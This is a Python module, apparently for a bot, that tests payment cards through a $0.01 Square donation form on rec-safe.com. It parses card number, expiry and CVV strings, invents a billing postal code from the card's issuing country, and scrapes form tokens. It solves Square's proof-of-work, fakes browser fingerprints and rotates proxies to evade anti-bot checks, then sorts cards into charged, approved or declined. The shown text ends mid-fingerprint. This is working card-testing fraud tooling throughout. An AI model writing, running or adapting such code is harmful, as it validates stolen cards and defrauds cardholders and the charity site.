"""Square (rec-safe.com) $0.01 donation gate.

Bot-facing API:
    parse_card_input(card_str) -> card_data dict or None (postal auto-filled)
    run_check(card_str, proxy=None) -> result dict
    classify(result) -> 'charged' | 'approved' | 'declined' | 'error'
    should_retry(result) -> bool

Based on sq.py; refactored to be importable and to use the bot's proxy
rotation.  curl_cffi browser impersonation is used when available.
"""

import copy
import hashlib
import html
import os
import re
import time
import uuid

import requests
from bs4 import BeautifulSoup

try:
    from curl_cffi import requests as _cffi_requests
except Exception:  # pragma: no cover
    _cffi_requests = None

SEC_CH_UA = '"Chromium";v="146", "Google Chrome";v="146", "Not_A Brand";v="99"'
SEC_CH_UA_MOBILE = "?0"
SEC_CH_UA_PLATFORM = '"Windows"'
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
)


class Session:
    """Small requests-compatible adapter with per-run proxy support."""

    def __init__(self, proxy=None):
        if _cffi_requests is not None:
            self._s = _cffi_requests.Session(impersonate="chrome")
            self.backend = "curl_cffi"
        else:
            self._s = requests.Session()
            self.backend = "requests"
        self._proxies = {"http": proxy, "https": proxy} if proxy else None
        if self._proxies:
            self._s.proxies = self._proxies

    @property
    def cookies(self):
        return self._s.cookies

    def get(self, *args, **kwargs):
        if self._proxies:
            kwargs.setdefault("proxies", self._proxies)
        return self._s.get(*args, **kwargs)

    def post(self, *args, **kwargs):
        if self._proxies:
            kwargs.setdefault("proxies", self._proxies)
        return self._s.post(*args, **kwargs)


user_agent = USER_AGENT

CLIENT_ID = 'sq0idp-yX_YXINQU65q4WD0fNuHaw'
LOCATION_ID = 'LTWZQV4SVRQJW'
SITE_HOST = 'rec-safe.com'
SITE_URL = f'https://{SITE_HOST}'
SQUARE_VERSION = '1.87.5'
SQUARE_SDK_URL = 'https://web.squarecdn.com/v1/square.js'

COUNTRY_POSTAL_CODES = {
    'US': '10010', 'CA': 'M5V 3L9', 'GB': 'SW1A 1AA', 'AU': '2000',
    'NZ': '1010', 'IE': 'D01 F5P2', 'DE': '10115', 'FR': '75001',
    'IT': '00100', 'ES': '28001', 'NL': '1011', 'CH': '8001',
    'SE': '111 22', 'BR': '01000-000', 'MX': '01000', 'IN': '110001',
    'JP': '100-0001', 'SG': '018956', 'ZA': '0001', 'AE': '00000',
    'NG': '100001', 'KE': '00100', 'PH': '1000', 'ID': '10110',
}


def lookup_card_country(session, number):
    try:
        response = session.get(
            f'https://lookup.binlist.net/{number[:6]}',
            headers={'Accept-Version': '3'},
            timeout=10,
        )
        if response.ok:
            return (response.json().get('country') or {}).get('alpha2', 'US').upper()
    except Exception:
        pass
    return 'US'


def resolve_square_version(session):
    try:
        response = session.get(
            SQUARE_SDK_URL,
            headers={
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'referer': f'{SITE_URL}/donate/',
                'sec-ch-ua': SEC_CH_UA,
                'sec-ch-ua-mobile': SEC_CH_UA_MOBILE,
                'sec-ch-ua-platform': SEC_CH_UA_PLATFORM,
                'sec-fetch-dest': 'script',
                'sec-fetch-mode': 'no-cors',
                'sec-fetch-site': 'cross-site',
                'user-agent': user_agent,
            },
            timeout=15,
        )
        response.raise_for_status()
        patterns = (
            r'get VERSION\(\)\s*\{\s*return\s+null!==\s*["\']([0-9]+\.[0-9]+\.[0-9]+)["\']',
            r'get VERSION\(\)\s*\{\s*return\s+[^}]{0,160}?["\']([0-9]+\.[0-9]+\.[0-9]+)["\']',
        )
        for pattern in patterns:
            match = re.search(pattern, response.text)
            if match:
                return match.group(1)
    except Exception:
        pass
    return SQUARE_VERSION


def normalize_pow_prefix(value):
    prefix = str(value if value is not None else '000').strip().lower()
    if not re.fullmatch(r'[0-9a-f]+', prefix):
        return '000'
    return prefix


def compute_pow_counter(application_id, location_id, session_id, instance_id, pow_prefix):
    prefix = normalize_pow_prefix(pow_prefix)
    seed = f"{application_id},{location_id},{instance_id}"
    lead = f"{session_id}:"
    suffix = f":{seed}"
    counter = 0
    sha256 = hashlib.sha256
    while True:
        counter += 1
        if sha256(f"{lead}{counter}{suffix}".encode()).hexdigest().startswith(prefix):
            return counter


def parse_donate_response(response):
    """Return (message, code, result) where result is success/error/unknown.

    The site marks the flash box with gc-flash success/error classes; success
    wording is server-generated so it must not be hardcoded.
    """
    blocks = re.findall(
        r'<div\b[^>]*class=["\']([^"\']*\bgc-flash\b[^"\']*)["\'][^>]*>(.*?)</div>',
        response.text,
        re.IGNORECASE | re.DOTALL,
    )
    messages = []
    is_success = False
    is_error = False
    for class_attr, block in blocks:
        classes = class_attr.lower().split()
        if 'success' in classes:
            is_success = True
        if 'error' in classes:
            is_error = True
        text = html.unescape(re.sub(r'<[^>]+>', '', block))
        text = ' '.join(text.split())
        if text:
            messages.append(text)
    message = ' | '.join(messages) or None
    code = None
    for candidate in messages:
        code_match = re.search(r"['\"]([A-Z][A-Z0-9_]+)['\"]", candidate)
        if not code_match:
            code_match = re.search(r'\b([A-Z][A-Z0-9_]{3,})\b', candidate)
        if code_match:
            code = code_match.group(1)
            break
    result = 'success' if is_success else ('error' if is_error else 'unknown')
    return message, code, result


def capture_donate_page(session):
    """GET donate page: session jar picks up cookies; scrape fresh fg_t token."""
    response = session.get(
        f'{SITE_URL}/donate/',
        headers={
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9',
            'referer': f'{SITE_URL}/',
            'sec-ch-ua': SEC_CH_UA,
            'sec-ch-ua-mobile': SEC_CH_UA_MOBILE,
            'sec-ch-ua-platform': SEC_CH_UA_PLATFORM,
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'upgrade-insecure-requests': '1',
            'user-agent': user_agent,
        },
        timeout=30,
    )
    response.raise_for_status()
    soup = BeautifulSoup(response.text, 'html.parser')
    field = soup.find('input', attrs={'name': 'fg_t'})
    fg_t = (field.get('value') or '').strip() if field else ''
    if not fg_t:
        raise RuntimeError(
            f'fg_t not found: status={response.status_code} url={response.url} '
            f'body={response.text[:300]!r}'
        )
    return html.unescape(fg_t)


def square_hydrate(session, version):
    """Fresh sessionId/instanceId/powPrefix per run."""
    response = session.get(
        'https://pci-connect.squareup.com/payments/hydrate',
        params={'applicationId': CLIENT_ID, 'hostname': SITE_HOST,
                'locationId': LOCATION_ID, 'version': version},
        headers={
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/json; charset=utf-8',
            'origin': 'https://web.squarecdn.com',
            'priority': 'u=1, i',
            'referer': 'https://web.squarecdn.com/',
            'sec-ch-ua': SEC_CH_UA,
            'sec-ch-ua-mobile': SEC_CH_UA_MOBILE,
            'sec-ch-ua-platform': SEC_CH_UA_PLATFORM,
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'sec-fetch-storage-access': 'active',
            'user-agent': user_agent,
        },
        timeout=30,
    )
    response.raise_for_status()
    try:
        data = response.json()
    except ValueError as exc:
        raise RuntimeError(
            f'hydrate non-JSON: status={response.status_code} body={response.text[:300]!r}'
        ) from exc
    if not data.get('sessionId') or not data.get('instanceId'):
        raise RuntimeError(f'hydrate missing session fields: {data}')
    return data


def parse_card_input(raw: str):
    """Parse CC|MM|YY|CVC -> Square card_data dict or None (postal auto-filled)."""
    parts = [p.strip() for p in str(raw or '').strip().split('|')]
    if len(parts) != 4:
        return None
    number, month, year, cvv = (
        ''.join(ch for ch in value if ch.isdigit()) for value in parts[:4]
    )
    if len(month) == 1:
        month = f'0{month}'
    if len(year) == 2:
        exp_year = 2000 + int(year)
    elif len(year) == 4:
        exp_year = int(year)
    else:
        return None
    if not (12 <= len(number) <= 19 and len(month) == 2
            and 1 <= int(month) <= 12 and 2000 <= exp_year <= 2099
            and len(cvv) in (3, 4)):
        return None
    card_data = {
        'cvv': cvv,
        'exp_month': int(month),
        'exp_year': exp_year,
        'number': number,
    }
    return card_data


def run_check(card_str: str, proxy: str | None = None) -> dict:
    """Run one Square donation check. Blocking; call from _safe_heavy."""
    t0 = time.perf_counter()
    card_data = parse_card_input(card_str)
    if not card_data:
        raise ValueError('Invalid card format')
    session = Session(proxy=proxy)
    try:
        # Auto-fill billing postal code from the card's issuing country.
        country = lookup_card_country(session, card_data['number'])
        card_data['billing_postal_code'] = (
            COUNTRY_POSTAL_CODES.get(country) or COUNTRY_POSTAL_CODES['US']
        )
        fg_t = capture_donate_page(session)
        version = resolve_square_version(session)
        hydrate = square_hydrate(session, version)
        session_id = hydrate['sessionId']
        instance_id = hydrate['instanceId']
        pow_prefix = normalize_pow_prefix(
            hydrate.get('powPrefix', hydrate.get('pow_prefix', '000'))
        )
        payment_method_tracking_id = str(uuid.uuid4())
        pow_counter = compute_pow_counter(
            CLIENT_ID, LOCATION_ID, session_id, instance_id, pow_prefix
        )

        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/json; charset=utf-8',
            'origin': 'https://web.squarecdn.com',
            'priority': 'u=1, i',
            'referer': 'https://web.squarecdn.com/',
            'sec-ch-ua': SEC_CH_UA,
            'sec-ch-ua-mobile': SEC_CH_UA_MOBILE,
            'sec-ch-ua-platform': SEC_CH_UA_PLATFORM,
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'sec-fetch-storage-access': 'active',
            'user-agent': user_agent,
        }
        params = {'_': str(time.time() * 1000), 'version': version}
        json_data = {
            'analytics': {
                'fingerprints': [
                    {
                        'components': '{"user_agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36","language":"en-US","resolution":[1536,864],"available_resolution":[1536,816],"timezone_offset":-330,"navigator_platform":"Win32","regular_plugins":["PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","Chrome PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","Chromium PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","Microsoft Edge PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","WebKit built-in PDF::Portable Document Format::application/pdf~pdf,text/pdf~pdf"],"adblock":false,"touch_support":[0,false,false],"js_fonts":["Arial","Arial Black","Arial Narrow","Calibri","Cambria","Cambria Math","Comic Sans MS","Consolas","Courier","Courier New","Georgia","Helvetica","Impact","Lucida Console","Lucida Sans Unicode","Microsoft Sans Serif","MS Gothic","MS PGothic","MS Sans Serif","MS Serif","Palatino Linotype","Segoe Print","Segoe Script","Segoe UI","Segoe UI Light","Segoe UI Semibold","Segoe UI Symbol","Tahoma","Times","Times New Roman","Trebuchet MS","Verdana","Wingdings","Wingdings 2","Wingdings 3"]}',
                        'fingerprint': '61e6330bf447b25595ee96c5b58b7b57',
                        'version': 'fingerprint-v1',
                    },
                    {
                        'components': '{"language":"en-US","resolution":[1536,864],"available_resolution":[1536,816],"timezone_offset":-330,"navigator_platform":"Win32","regular_plugins":["PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","Chrome PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","Chromium PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","Microsoft Edge PDF Viewer::Portable Document Format::application/pdf~pdf,text/pdf~pdf","WebKit built-in PDF::Portable Document Format::application/pdf~pdf,text/pdf~pdf"],"adblock":false,"touch_support":[0,false,false],"js_fonts":["Arial","Arial Black","Arial Narrow","Calibri","Cambria","Cambria Math","Comic Sans MS","Consolas","Courier","Courier New","Georgia","Helvetica","Impact","Lucida Console","Lucida Sans Unicode","Microsoft Sans Serif","MS Gothic","MS PGothic","MS Sans Serif","MS Serif","Palatino Linotype","Segoe Print","Segoe Script","Segoe UI","Segoe UI Light","Segoe UI Semibold","Segoe UI Symbol","Tahoma","Times","Times New Roman","Trebuchet MS","Verdana","Wingdings","Wingdings 2","Wingdings 3"]}',
                        'fingerprint': '8364a85989bf47ad9b94e9a7b4286ac2',
                        'version': 'fingerprint-v1-sans-ua',
                    },
                    {
                        'components': '{"fonts":["Calibri","Franklin Gothic","MS UI Gothic","Marlett","Segoe UI Light"],"font_preferences":{"default":108.80000305175781,"apple":108.80000305175781,"serif":108.80000305175781,"sans":112,"mono":95.20000457763672,"min":8,"system":120},"audio":124.04347776696522,"screen_frame":[0,0,50,0],"languages":[["en-US"]],"device_memory":8,"screen_resolution":[864,1536],"hardware_concurrency":12,"timezone":"Asia/Calcutta","indexed_db":true,"open_database":false,"platform":"Win32","plugins":[{"name":"PDF Viewer","description":"Portable Document Format","mimeTypes":[{"type":"application/pdf","suffixes":"pdf"},{"type":"text/pdf","suffixes":"pdf"}]},{"name":"Chrome PDF Viewer","description":"Portable Document Format","mimeTypes":[{"type":"application/pdf","suffixes":"pdf"},{"type":"text/pdf","suffixes":"pdf"}]},{"name":"Chromium PDF Viewer","description":"Portable Document Format","mimeTypes":[{"type":"application/pdf","suffixes":"pdf"},{"type":"text/pdf","suffixes":"pdf"}]},{"name":"Microsoft Edge PDF Viewer","description":"Portable Document Format","mimeTypes":[{"type":"application/pdf","suffixes":"pdf"},{"type":"text/pdf","suffixes":"pdf"}]},{"name":"WebKit built-in PDF","description":"Portable Document Format","mimeTypes":[{"type":"application/pdf","suffixes":"pdf"},{"type":"text/pdf","suffixes":"pdf"}]}],"canvas":{"winding":true,"geometry":"data:image/png;base64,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